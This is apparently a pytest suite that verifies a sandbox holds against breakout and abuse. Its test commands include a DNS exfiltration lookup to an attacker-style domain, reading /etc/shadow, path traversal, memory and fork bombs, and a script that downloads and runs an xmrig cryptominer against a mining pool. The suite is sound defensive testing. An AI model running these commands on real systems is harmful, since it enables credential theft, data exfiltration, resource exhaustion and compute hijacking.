"""Adversarial Sandbox Isolation Test Suite (Task 157).

Validates Phase 1b security controls against sandbox abuse and breakout attempts:
1. Network Egress Validation:
   - Direct TCP socket connections to non-allowlisted external IPs/ports.
   - HTTP/HTTPS curl egress attempts to external hosts.
   - DNS exfiltration and covert side-channel lookups.
   - Distinguishing immediate active network rejection (ENETUNREACH / Errno 101)
     from silent drops enforced via supervisor timeouts.
2. File System Boundary Validation:
   - Access to sensitive host files (/etc/shadow, /etc/sudoers) blocked or safe.
   - Path traversal (../../../..) cannot escape the container mount namespace.
   - Docker daemon socket (/var/run/docker.sock) is inaccessible.
3. Resource Exhaustion Validation:
   - Memory allocation bombs killed by the kernel OOM killer (exit 137).
   - CPU busy loops terminated by the supervisor timeout (exit 124/137).
   - Fork bombs bounded by pids_limit (preventing host PID starvation).
4. Lifecycle & Teardown Validation:
   - Detached, long-lived background processes (nohup sleep 9999 &) killed upon teardown.
   - Temporal teardown activity (teardown_sandbox_activity) idempotency and cleanup.
5. Miner Simulation Test:
   - Full adversary scenario attempting binary download, chmod +x, mining pool
     outbound socket connection, and CPU load. Hard-fails at egress; destroyed cleanly.
6. Provider Agnosticism:
   - Deterministic verification across configured providers (local/docker, e2b, modal).

Safety First: All adversarial payloads execute strictly inside the isolated sandbox target,
never on the host CI/CD runner.
"""

from __future__ import annotations

import getpass
import os
import tempfile
import uuid
from pathlib import Path
from unittest.mock import AsyncMock, patch

import pytest
from app.activities.run_execution import teardown_sandbox_activity, workspace_dir_for
from app.core.config import settings
from app.services.sandbox.base import (
    SandboxProvider,
    SandboxSpec,
    get_sandbox_provider,
)
from app.services.sandbox.docker_provider import DockerSandboxProvider
from temporalio.exceptions import ApplicationError

# ============================================================================
# Category 1: Network Egress & DNS Validation
# ============================================================================


class TestNetworkEgressIsolation:
    """Validates that compute sandboxes cannot establish outbound network connections."""

    @pytest.mark.asyncio
    async def test_egress_tcp_socket_to_external_ip_blocked(
        self, live_adversarial_sandbox
    ):
        """Attacker attempts to open a raw TCP socket to an external IP (e.g. 1.1.1.1:80).

        Must be actively blocked immediately (ENETUNREACH / Errno 101) or timed out
        by the supervisor. Outbound traffic must never leave the sandbox.
        """
        provider, handle, _ = live_adversarial_sandbox

        cmd = (
            'python3 -c "'
            "import socket\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "s.settimeout(3.0)\n"
            "try:\n"
            "    s.connect(('1.1.1.1', 80))\n"
            "    print('CONNECTED')\n"
            "except OSError as e:\n"
            "    print(f'BLOCKED:{e.errno}:{e.strerror}')\n"
            '"'
        )
        result = await provider.exec(handle, cmd, timeout_s=5)

        assert "CONNECTED" not in result.stdout
        assert "BLOCKED" in result.stdout or result.exit_code != 0
        # Active firewall/network_mode='none' raises Errno 101 (Network is unreachable)
        output = (result.stdout + result.stderr).lower()
        assert (
            any(
                phrase in output
                for phrase in (
                    "network is unreachable",
                    "101",
                    "blocked",
                    "timed out",
                    "connection refused",
                )
            )
            or result.timed_out
        )

    @pytest.mark.asyncio
    async def test_egress_curl_to_external_domain_blocked(
        self, live_adversarial_sandbox
    ):
        """Attacker attempts to send an HTTP request using curl to an external domain.

        Must fail with network unreachability (curl error 7 / couldn't connect,
        or curl error 6 / couldn't resolve host) within the timeout window.
        """
        provider, handle, _ = live_adversarial_sandbox

        cmd = "curl -v --connect-timeout 2 http://example.com"
        result = await provider.exec(handle, cmd, timeout_s=5)

        assert result.exit_code != 0
        combined = (result.stdout + result.stderr).lower()
        # Assert active network unreachability or failure to connect
        assert (
            any(
                indicator in combined
                for indicator in (
                    "network is unreachable",
                    "could not connect",
                    "couldn't connect",
                    "could not resolve host",
                    "failed to connect",
                )
            )
            or result.timed_out
        )

    @pytest.mark.asyncio
    async def test_dns_exfiltration_side_channel_blocked(
        self, live_adversarial_sandbox
    ):
        """Attacker attempts to exfiltrate secret data via DNS query tunneling.

        E.g., resolving `secret-token-payload.malicious-exfil.attacker.com`.
        DNS lookups must actively fail with resolution errors.
        """
        provider, handle, _ = live_adversarial_sandbox

        exfil_domain = f"exfil-{uuid.uuid4().hex[:12]}.attacker-domain-control.org"
        cmd = (
            f'python3 -c "'
            f"import socket\n"
            f"try:\n"
            f"    ip = socket.gethostbyname('{exfil_domain}')\n"
            f"    print(f'RESOLVED:{{ip}}')\n"
            f"except Exception as e:\n"
            f"    print(f'DNS_BLOCKED:{{type(e).__name__}}')\n"
            f'"'
        )
        result = await provider.exec(handle, cmd, timeout_s=5)

        assert "RESOLVED:" not in result.stdout
        combined = (result.stdout + result.stderr).lower()
        assert "dns_blocked" in combined or any(
            indicator in combined
            for indicator in (
                "gaierror",
                "temporary failure in name resolution",
                "name or service not known",
                "network is unreachable",
            )
        )

    @pytest.mark.asyncio
    async def test_dns_exfiltration_cli_tools_blocked(self, live_adversarial_sandbox):
        """Attacker attempts DNS exfiltration using CLI utilities (nslookup, dig, getent).

        Commands must fail with non-zero exit codes, resolution failure, or missing tool,
        preventing any data transmission over DNS queries.
        """
        provider, handle, _ = live_adversarial_sandbox

        exfil_host = f"data-exfil-{uuid.uuid4().hex[:8]}.malicious.test"
        cmd = f"getent hosts {exfil_host} || nslookup {exfil_host} 2>&1"
        result = await provider.exec(handle, cmd, timeout_s=5)

        assert result.exit_code != 0

    @pytest.mark.asyncio
    async def test_network_egress_active_rejection_vs_silent_drop_timeout(
        self, live_adversarial_sandbox
    ):
        """Edge Case: Distinguish active firewall rejection vs silent drop timeouts.

        1. Active firewall rejection (network_mode='none') fails immediately with
           ENETUNREACH / Errno 101 without hanging indefinitely.
        2. Silent drop firewalls are forcefully killed within the supervisor timeout_s constraint.
        """
        provider, handle, _ = live_adversarial_sandbox

        # Fast socket probe measuring execution latency
        probe_cmd = (
            'python3 -c "'
            "import socket, time\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "start = time.time()\n"
            "try:\n"
            "    s.connect(('198.51.100.1', 80))\n"
            "except OSError as e:\n"
            "    elapsed = time.time() - start\n"
            "    print(f'ELAPSED:{elapsed:.3f}:ERRNO:{e.errno}')\n"
            '"'
        )
        result = await provider.exec(handle, probe_cmd, timeout_s=4)

        # Assert connection did not succeed
        assert (
            result.exit_code == 0
        )  # Python script caught the error and printed ELAPSED
        assert "ELAPSED:" in result.stdout
        # Active isolation drops/rejects fast (< 1.5 seconds)
        parts = result.stdout.strip().split(":")
        elapsed_sec = float(parts[1])
        assert elapsed_sec < 2.0, (
            f"Network probe hung for {elapsed_sec}s instead of fast rejection"
        )

    @pytest.mark.asyncio
    async def test_network_isolation_no_default_gateway(self, live_adversarial_sandbox):
        """Verify the sandbox environment has no default gateway routing table entries."""
        provider, handle, _ = live_adversarial_sandbox

        # Under network_mode='none', /proc/net/route contains only the header line
        cmd = "cat /proc/net/route"
        result = await provider.exec(handle, cmd, timeout_s=3)

        assert result.exit_code == 0
        lines = [
            line.strip() for line in result.stdout.strip().splitlines() if line.strip()
        ]
        # Header line exists, but no network interface routes exist (except possibly loopback)
        route_entries = lines[1:]
        assert len(route_entries) == 0


# ============================================================================
# Category 2: File System Boundary Validation
# ============================================================================


class TestFileSystemBoundaryIsolation:
    """Validates that the sandbox cannot access files outside the workspace."""

    @pytest.mark.asyncio
    async def test_read_sensitive_system_files_blocked_or_safe(
        self, live_adversarial_sandbox
    ):
        """Attacker attempts to read /etc/shadow or /etc/sudoers.

        Must either be blocked with permission denied, or return safe/empty container dummy
        data that contains no host user accounts or valid password hashes.
        """
        provider, handle, _ = live_adversarial_sandbox

        result = await provider.exec(handle, "cat /etc/shadow", timeout_s=3)

        current_host_user = getpass.getuser()
        if result.exit_code != 0:
            # Blocked with permission denied
            assert "permission denied" in result.stderr.lower() or result.exit_code in (
                1,
                126,
                127,
            )
        else:
            # If readable in container namespace, must be safe dummy data with NO host secrets
            assert current_host_user not in result.stdout
            for line in result.stdout.splitlines():
                if ":" in line:
                    parts = line.split(":")
                    if len(parts) > 1:
                        # Password hash must be locked ('*' or '!') - not a real password hash
                        assert parts[1] in ("*", "!", "")

    @pytest.mark.asyncio
    async def test_directory_traversal_cannot_escape_workspace_to_host(
        self, live_adversarial_sandbox
    ):
        """Attacker attempts directory traversal (../../..) to reach the host filesystem.

        A canary file placed on the host outside the mounted workspace directory
        must NOT be reachable from inside the sandbox.
        """
        provider, handle, _ = live_adversarial_sandbox

        # Create a canary secret in the host's temp directory outside the container's workspace
        canary_filename = f"host_canary_{uuid.uuid4().hex}.txt"
        canary_path = Path(tempfile.gettempdir()) / canary_filename
        canary_token = f"CANARY_SECRET_{uuid.uuid4().hex}"
        canary_path.write_text(canary_token)

        try:
            # Attempt to traverse out of /workspace into the host temp directory
            cmd = f"cat /workspace/../../../../tmp/{canary_filename}"
            result = await provider.exec(handle, cmd, timeout_s=3)

            assert canary_token not in result.stdout
            assert result.exit_code != 0 or "no such file" in result.stderr.lower()
        finally:
            if canary_path.exists():
                canary_path.unlink()

    @pytest.mark.asyncio
    async def test_docker_socket_is_not_accessible(self, live_adversarial_sandbox):
        """Attacker attempts to mount or access the host Docker daemon socket.

        Mounting /var/run/docker.sock is a catastrophic breakout vector. It must not exist.
        """
        provider, handle, _ = live_adversarial_sandbox

        result = await provider.exec(
            handle, "test -S /var/run/docker.sock", timeout_s=3
        )
        assert result.exit_code != 0

        # Attempting to query Docker socket via curl or python socket fails
        cmd = "python3 -c \"import os; print(os.path.exists('/var/run/docker.sock'))\""
        result_py = await provider.exec(handle, cmd, timeout_s=3)
        assert result_py.stdout.strip() == "False"

    @pytest.mark.asyncio
    async def test_container_fs_mutations_do_not_leak_to_host(
        self, live_adversarial_sandbox
    ):
        """Attacker writes files inside the container root or /tmp.

        These mutations must be strictly isolated to the container's copy-on-write
        layer and must NEVER appear in the host root or host /tmp directory.
        """
        provider, handle, _ = live_adversarial_sandbox

        unique_marker = f"CONTAINER_LEAK_TEST_{uuid.uuid4().hex}"
        cmd = f"echo '{unique_marker}' > /tmp/{unique_marker}.txt"
        result = await provider.exec(handle, cmd, timeout_s=3)
        assert result.exit_code == 0

        # Host system /tmp must NOT have this file
        host_leak_path = os.path.join(tempfile.gettempdir(), f"{unique_marker}.txt")
        assert not os.path.exists(host_leak_path)


# ============================================================================
# Category 3: Resource Exhaustion Validation
# ============================================================================


class TestResourceExhaustionIsolation:
    """Validates that resource bombs (memory, CPU, forks) are contained and killed."""

    @pytest.mark.asyncio
    async def test_memory_exhaustion_killed_by_oom(self, live_adversarial_sandbox):
        """Attacker attempts a memory exhaustion bomb (allocating 500MB with 128MB limit).

        The Linux kernel OOM killer inside the container supervisor must kill the process
        (SIGKILL exit code 137 / -1) without locking up or exhausting host RAM.
        """
        provider, handle, _ = live_adversarial_sandbox

        # Spec was provisioned with memory_mb=128; allocate 500MB and touch every page
        # so the cgroup actually charges resident memory (untouched virtual alloc never OOMs).
        cmd = 'python3 -c "b = bytearray(500 * 1024 * 1024)\nfor i in range(0, len(b), 4096): b[i] = 1\nprint(len(b))"'
        result = await provider.exec(handle, cmd, timeout_s=10)

        # 137 = SIGKILL by OOM killer, or MemoryError
        assert (
            result.exit_code in (137, 1, -1) or "memoryerror" in result.stderr.lower()
        )

        # Verify the container is still responsive to subsequent commands
        health_check = await provider.exec(handle, "echo healthy", timeout_s=3)
        assert health_check.exit_code == 0
        assert health_check.stdout.strip() == "healthy"

    @pytest.mark.asyncio
    async def test_cpu_busy_loop_terminated_by_supervisor_timeout(
        self, live_adversarial_sandbox
    ):
        """Attacker attempts to max out CPU indefinitely (`while True: pass`).

        The supervisor wrapper (`timeout -k 5 ...`) must forcefully kill the command
        within the allotted timeout without affecting host CPU stability.
        """
        provider, handle, _ = live_adversarial_sandbox

        timeout_seconds = 2
        cmd = 'python3 -c "while True: pass"'
        result = await provider.exec(handle, cmd, timeout_s=timeout_seconds)

        assert result.timed_out is True
        # 124 = SIGTERM from GNU timeout, 137 = SIGKILL from timeout -k
        assert result.exit_code in (124, 137, -1)

        # Verify container supervisor recovered cleanly
        probe = await provider.exec(handle, "echo supervisor_recovered", timeout_s=3)
        assert probe.exit_code == 0
        assert probe.stdout.strip() == "supervisor_recovered"

    @pytest.mark.asyncio
    async def test_fork_bomb_bounded_by_pids_limit(self, live_adversarial_sandbox):
        """Attacker attempts a fork bomb to exhaust OS process table entries.

        Safety: Wrapped to execute ONLY inside the sandboxed target with pids_limit=32.
        The container's PID cgroup must reject further forks (Resource temporarily unavailable)
        or kill the process group without starving host PIDs.
        """
        provider, handle, _ = live_adversarial_sandbox

        # Spawn up to 64 processes in a container capped at 32 PIDs
        cmd = (
            'python3 -c "'
            "import os, time\n"
            "try:\n"
            "    for i in range(64):\n"
            "        pid = os.fork()\n"
            "        if pid == 0:\n"
            "            time.sleep(1)\n"
            "            os._exit(0)\n"
            "    print('ALL_FORKED')\n"
            "except BlockingIOError as e:\n"
            "    print(f'FORK_PREVENTED:{e.errno}')\n"
            '"'
        )
        result = await provider.exec(handle, cmd, timeout_s=5)

        combined = (result.stdout + result.stderr).lower()
        assert "ALL_FORKED" not in result.stdout
        assert (
            "fork_prevented" in combined
            or "resource temporarily unavailable" in combined
            or "blockingioerror" in combined
            or result.exit_code != 0
            or result.timed_out
        )


# ============================================================================
# Category 4: Lifecycle & Teardown Validation
# ============================================================================


class TestLifecycleAndTeardownIsolation:
    """Validates that background processes are purged and resources destroyed on teardown."""

    @pytest.mark.asyncio
    async def test_detached_background_process_killed_on_teardown(
        self, tight_sandbox_spec, mock_db_pool, docker_available
    ):
        """Attacker spawns a detached, long-lived background process (e.g. `nohup sleep 9999 &`).

        Executing the Temporal sandbox teardown activity must ensure the background
        process does not survive teardown.
        """
        import docker

        if not docker_available:
            pytest.skip("Docker daemon is unavailable for live sandbox tests")
        provider = DockerSandboxProvider()
        handle = await provider.provision(tight_sandbox_spec)

        try:
            # Spawn detached background process inside the container
            cmd = "nohup sleep 9999 >/dev/null 2>&1 &"
            await provider.exec(handle, cmd, timeout_s=3)

            # Confirm the process is running inside the container
            ps_check = await provider.exec(handle, "ps aux", timeout_s=3)
            assert "sleep 9999" in ps_check.stdout

            # Wire up mock DB pool to return the run's sandbox_id
            pool, _ = mock_db_pool(sandbox_id=handle.name)

            with (
                patch("app.activities.run_execution.get_db_pool", return_value=pool),
                patch(
                    "app.activities.run_execution.emit_event",
                    new=AsyncMock(return_value={"id": str(uuid.uuid4())}),
                ),
            ):
                # Execute the real Temporal teardown activity
                teardown_result = await teardown_sandbox_activity(
                    tight_sandbox_spec.run_id
                )

            assert teardown_result["torn_down"] is True
            assert teardown_result["sandbox_id"] == handle.name

            # Assert container is destroyed on the Docker engine
            docker_client = docker.from_env()
            with pytest.raises(docker.errors.NotFound):
                docker_client.containers.get(handle.name)

            # Assert workspace directory was removed
            workspace = workspace_dir_for(tight_sandbox_spec.run_id)
            assert not os.path.exists(workspace)

        finally:
            try:
                await provider.teardown(handle)
            except Exception:  # noqa: BLE001, S110
                pass

    @pytest.mark.asyncio
    async def test_teardown_activity_is_idempotent(self, mock_db_pool):
        """Teardown activity should handle missing sandbox or double teardown gracefully."""
        run_id = f"adv-idempotent-{uuid.uuid4()}"
        pool, _ = mock_db_pool(sandbox_id=None)

        with patch("app.activities.run_execution.get_db_pool", return_value=pool):
            result = await teardown_sandbox_activity(run_id)

        assert result["torn_down"] is False
        assert "no sandbox_id" in result["reason"]


# ============================================================================
# Category 5: Suggested Test — The Miner Simulation Test
# ============================================================================


class TestMinerSimulation:
    """Simulates an adversary attempting to deploy and execute a crypto miner payload."""

    @pytest.mark.asyncio
    async def test_crypto_miner_attack_sequence_hard_fails_at_egress(
        self, live_adversarial_sandbox
    ):
        """Attacker simulates a cryptominer deployment:

        1. Attempts to download external binary (xmrig) from external URL.
        2. Attempts to chmod +x the downloaded binary.
        3. Attempts to establish an outbound mining pool connection.
        4. Attempts to max out CPU cores.

        Asserts:
        - The sequence hard-fails at step 1 (network egress download).
        - Binary is absent and never executed.
        - Sandbox teardown cleans up completely.
        """
        provider, handle, _ = live_adversarial_sandbox

        # Malicious miner installation script
        miner_payload = (
            "curl -f -s --connect-timeout 2 "
            "https://raw.githubusercontent.com/malicious/xmrig/v6.20.0/xmrig "
            "-o /tmp/xmrig-miner "
            "&& chmod +x /tmp/xmrig-miner "
            "&& /tmp/xmrig-miner -o pool.minexmr.com:4444 -u 48minerwallet"
        )
        result = await provider.exec(handle, miner_payload, timeout_s=5)

        # Must fail at initial network egress stage
        assert result.exit_code != 0

        # Assert the binary was NEVER created on disk
        verify_binary = await provider.exec(
            handle, "test -f /tmp/xmrig-miner", timeout_s=3
        )
        assert verify_binary.exit_code != 0

        # Assert no miner process is running inside the container
        ps_result = await provider.exec(handle, "pgrep -x xmrig-miner", timeout_s=3)
        assert ps_result.exit_code != 0

        # Assert the sandbox is safely destroyed
        await provider.teardown(handle)
        import docker

        docker_client = docker.from_env()
        with pytest.raises(docker.errors.NotFound):
            docker_client.containers.get(handle.name)


# ============================================================================
# Category 6: Provider Agnosticism & Unit Safety Mock Tests
# ============================================================================


class TestProviderAgnosticism:
    """Verifies isolation assertions and contract compliance across providers."""

    def test_factory_refuses_when_provider_unset(self, monkeypatch):
        """Unconfigured deployments must refuse execution before touching Docker."""
        monkeypatch.setattr(settings, "SANDBOX_PROVIDER", None)
        with (
            patch("docker.from_env") as docker,
            pytest.raises(ApplicationError, match="Sandbox execution refused") as exc,
        ):
            get_sandbox_provider()
        assert exc.value.non_retryable
        docker.assert_not_called()

    def test_factory_handles_e2b_and_missing_package(self, monkeypatch):
        """Explicit E2B requires the optional SDK."""
        monkeypatch.setattr(settings, "SANDBOX_PROVIDER", "e2b")
        monkeypatch.setattr(settings, "E2B_API_KEY", "test-key")
        with (
            patch.dict("sys.modules", {"e2b": None}),
            pytest.raises(ApplicationError, match="Sandbox execution refused") as exc,
        ):
            get_sandbox_provider()
        assert exc.value.non_retryable

    @pytest.mark.asyncio
    async def test_provider_agnostic_isolation_contract(self, mock_sandbox_provider):
        """Verifies that any provider implementing SandboxProvider enforces required contract."""
        spec = SandboxSpec(run_id="test-agnostic-1", user_id="audit-user")
        handle = await mock_sandbox_provider.provision(spec)
        assert handle.name == "mock-sb-test-agnostic-1"

        # 1. Egress blocked
        egress = await mock_sandbox_provider.exec(handle, "curl http://1.1.1.1")
        assert egress.exit_code != 0
        assert "Network is unreachable" in egress.stderr

        # 2. Filesystem boundary protected
        fs = await mock_sandbox_provider.exec(handle, "cat /etc/shadow")
        assert fs.exit_code != 0
        assert "Permission denied" in fs.stderr

        # 3. Resource exhaustion killed
        res = await mock_sandbox_provider.exec(handle, "python3 -c 'bytearray(10**9)'")
        assert res.exit_code == 137
        assert "out of memory" in res.stderr

        # 4. Teardown
        await mock_sandbox_provider.teardown(handle)
        assert handle.name in mock_sandbox_provider.torn_down_handles

    @pytest.mark.parametrize("provider", ["local", "docker", "unknown"])
    def test_factory_refuses_non_remote_providers(self, monkeypatch, provider):
        """Local backends are reserved for the legacy teardown path."""
        monkeypatch.setattr(settings, "SANDBOX_PROVIDER", provider)
        with (
            patch("docker.from_env") as docker,
            pytest.raises(ApplicationError, match="Sandbox execution refused") as exc,
        ):
            get_sandbox_provider()
        assert exc.value.non_retryable
        docker.assert_not_called()

    def test_sandbox_providers_implement_unified_security_interface(self):
        """Verifies that all sandbox providers expose provision, exec, and teardown."""
        from app.services.sandbox.e2b_provider import E2BSandboxProvider

        for provider_cls in (DockerSandboxProvider, E2BSandboxProvider):
            assert hasattr(provider_cls, "provision")
            assert hasattr(provider_cls, "exec")
            assert hasattr(provider_cls, "teardown")
            assert issubclass(provider_cls, SandboxProvider)
